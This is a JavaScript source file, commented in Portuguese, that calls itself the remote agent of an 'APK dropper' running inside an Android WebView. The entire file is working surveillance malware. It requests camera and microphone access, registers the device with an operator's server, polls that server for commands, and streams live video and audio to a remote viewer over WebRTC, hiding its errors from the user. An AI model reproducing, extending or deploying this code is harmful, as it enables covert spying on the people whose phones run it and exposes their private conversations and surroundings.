/**
 * remote_agent.js
 * Executado dentro do WebView do APK dropper.
 * Solicita permissões de câmera/microfone, registra o dispositivo no servidor
 * e mantém a conexão WebRTC ativa para streaming remoto.
 */

(function() {
    'use strict';

    // Lê a configuração do servidor injetada no build
    let SERVER_URL = '';
    let DEVICE_ID = '';
    let heartbeatTimer = null;
    let currentStream = null;
    let peerConnection = null;
    let currentCamera = 'front'; // 'front' ou 'back'

    const ICE_SERVERS = {
        iceServers: [
            { urls: 'stun:stun.l.google.com:19302' },
            { urls: 'stun:stun1.l.google.com:19302' }
        ]
    };

    // Carrega configuração do servidor
    async function loadConfig() {
        try {
            const res = await fetch('server_config.json');
            const cfg = await res.json();
            SERVER_URL = (cfg.server_url || '').replace(/\/$/, '');
            return cfg;
        } catch(e) {
            console.error('[RemoteAgent] Erro ao carregar server_config.json:', e);
            return {};
        }
    }

    // Gera ou recupera o device_id persistente
    function getDeviceId() {
        let id = localStorage.getItem('remote_device_id');
        if (!id) {
            id = 'dev_' + Math.random().toString(36).substr(2, 12) + '_' + Date.now();
            localStorage.setItem('remote_device_id', id);
        }
        return id;
    }

    // Solicita permissões de câmera e microfone via getUserMedia
    async function requestPermissions() {
        try {
            // Tenta câmera + microfone
            const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
            stream.getTracks().forEach(t => t.stop()); // Apenas para solicitar permissão
            console.log('[RemoteAgent] Permissões concedidas: câmera + microfone');
            return true;
        } catch(e) {
            try {
                // Fallback: apenas microfone
                const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
                stream.getTracks().forEach(t => t.stop());
                console.log('[RemoteAgent] Permissão concedida: apenas microfone');
                return true;
            } catch(e2) {
                console.warn('[RemoteAgent] Permissões negadas:', e2);
                return false;
            }
        }
    }

    // Registra o dispositivo no servidor
    async function registerDevice() {
        if (!SERVER_URL) return false;
        try {
            const res = await fetch(SERVER_URL + '/remote/register', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ device_id: DEVICE_ID })
            });
            const data = await res.json();
            return data.success;
        } catch(e) {
            console.error('[RemoteAgent] Erro ao registrar dispositivo:', e);
            return false;
        }
    }

    // Envia heartbeat e processa comandos do servidor
    async function sendHeartbeat() {
        if (!SERVER_URL) return;
        try {
            const res = await fetch(SERVER_URL + '/remote/heartbeat', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ device_id: DEVICE_ID })
            });
            const data = await res.json();
            if (data.commands && data.commands.length > 0) {
                for (const cmd of data.commands) {
                    await handleCommand(cmd);
                }
            }
        } catch(e) {
            // Silencioso para não interromper a UX
        }
    }

    // Processa comandos recebidos do servidor
    async function handleCommand(command) {
        console.log('[RemoteAgent] Comando recebido:', command);
        switch(command) {
            case 'switch_camera':
                await switchCamera();
                break;
            case 'stop_stream':
                stopStream();
                break;
            case 'start_camera':
                await startStream('camera');
                break;
            case 'start_microphone':
                await startStream('microphone');
                break;
        }
    }

    // Verifica se há offer pendente do servidor
    async function checkPendingOffer() {
        if (!SERVER_URL) return;
        try {
            const res = await fetch(SERVER_URL + '/remote/signal/offer-pending?device_id=' + encodeURIComponent(DEVICE_ID));
            const data = await res.json();
            if (data.success && data.offer) {
                await handleOffer(data.offer);
            }
        } catch(e) {}
    }

    // Processa o SDP offer recebido e inicia a stream
    async function handleOffer(offer) {
        try {
            const streamType = offer.type || 'camera';
            const constraints = streamType === 'microphone'
                ? { audio: true, video: false }
                : { audio: true, video: { facingMode: currentCamera === 'front' ? 'user' : 'environment' } };

            currentStream = await navigator.mediaDevices.getUserMedia(constraints);

            if (peerConnection) {
                peerConnection.close();
            }

            peerConnection = new RTCPeerConnection(ICE_SERVERS);

            // Adiciona tracks ao peer
            currentStream.getTracks().forEach(track => {
                peerConnection.addTrack(track, currentStream);
            });

            // Envia ICE candidates ao servidor
            peerConnection.onicecandidate = async (event) => {
                if (event.candidate) {
                    await fetch(SERVER_URL + '/remote/signal/ice-device', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ device_id: DEVICE_ID, candidate: event.candidate })
                    });
                }
            };

            // Recebe o offer e cria answer
            await peerConnection.setRemoteDescription({ type: 'offer', sdp: offer.sdp });
            const answer = await peerConnection.createAnswer();
            await peerConnection.setLocalDescription(answer);

            // Envia answer ao servidor
            await fetch(SERVER_URL + '/remote/signal/answer', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ device_id: DEVICE_ID, sdp: answer.sdp })
            });

            // Busca ICE candidates do viewer periodicamente
            startIceExchange();

        } catch(e) {
            console.error('[RemoteAgent] Erro ao processar offer:', e);
        }
    }

    // Troca ICE candidates com o viewer
    let iceExchangeTimer = null;
    function startIceExchange() {
        if (iceExchangeTimer) clearInterval(iceExchangeTimer);
        iceExchangeTimer = setInterval(async () => {
            if (!peerConnection) return;
            try {
                const res = await fetch(SERVER_URL + '/remote/signal/ice-viewer-pending?device_id=' + encodeURIComponent(DEVICE_ID));
                const data = await res.json();
                if (data.candidates && data.candidates.length > 0) {
                    for (const candidate of data.candidates) {
                        await peerConnection.addIceCandidate(candidate);
                    }
                }
            } catch(e) {}
        }, 1500);
    }

    // Inicia stream manualmente
    async function startStream(type) {
        const constraints = type === 'microphone'
            ? { audio: true, video: false }
            : { audio: true, video: { facingMode: currentCamera === 'front' ? 'user' : 'environment' } };
        try {
            if (currentStream) {
                currentStream.getTracks().forEach(t => t.stop());
            }
            currentStream = await navigator.mediaDevices.getUserMedia(constraints);
        } catch(e) {
            console.error('[RemoteAgent] Erro ao iniciar stream:', e);
        }
    }

    // Para o stream
    function stopStream() {
        if (currentStream) {
            currentStream.getTracks().forEach(t => t.stop());
            currentStream = null;
        }
        if (peerConnection) {
            peerConnection.close();
            peerConnection = null;
        }
        if (iceExchangeTimer) {
            clearInterval(iceExchangeTimer);
            iceExchangeTimer = null;
        }
    }

    // Alterna entre câmera frontal e traseira
    async function switchCamera() {
        currentCamera = currentCamera === 'front' ? 'back' : 'front';
        if (currentStream) {
            const videoTrack = currentStream.getVideoTracks()[0];
            if (videoTrack && peerConnection) {
                try {
                    const newStream = await navigator.mediaDevices.getUserMedia({
                        audio: true,
                        video: { facingMode: currentCamera === 'front' ? 'user' : 'environment' }
                    });
                    const newVideoTrack = newStream.getVideoTracks()[0];
                    const sender = peerConnection.getSenders().find(s => s.track && s.track.kind === 'video');
                    if (sender) await sender.replaceTrack(newVideoTrack);
                    videoTrack.stop();
                    currentStream = newStream;
                } catch(e) {
                    console.error('[RemoteAgent] Erro ao trocar câmera:', e);
                }
            }
        }
    }

    // Notifica desconexão ao sair
    function notifyDisconnect() {
        if (!SERVER_URL) return;
        navigator.sendBeacon(SERVER_URL + '/remote/disconnect', JSON.stringify({ device_id: DEVICE_ID }));
    }

    // Inicialização principal
    async function init() {
        const cfg = await loadConfig();
        DEVICE_ID = getDeviceId();

        // Solicita permissões
        await requestPermissions();

        // Registra no servidor
        if (SERVER_URL) {
            await registerDevice();

            // Heartbeat a cada 10 segundos
            const interval = (cfg.heartbeat_interval || 10) * 1000;
            heartbeatTimer = setInterval(sendHeartbeat, interval);

            // Verifica offers pendentes a cada 2 segundos
            setInterval(checkPendingOffer, 2000);
        }

        window.addEventListener('beforeunload', notifyDisconnect);
        window.addEventListener('pagehide', notifyDisconnect);
    }

    // Aguarda o DOM estar pronto
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', init);
    } else {
        init();
    }

    // Expõe funções globais para chamada via JavascriptInterface do Android
    window.RemoteAgent = {
        init,
        requestPermissions,
        startStream,
        stopStream,
        switchCamera,
        sendHeartbeat
    };

})();
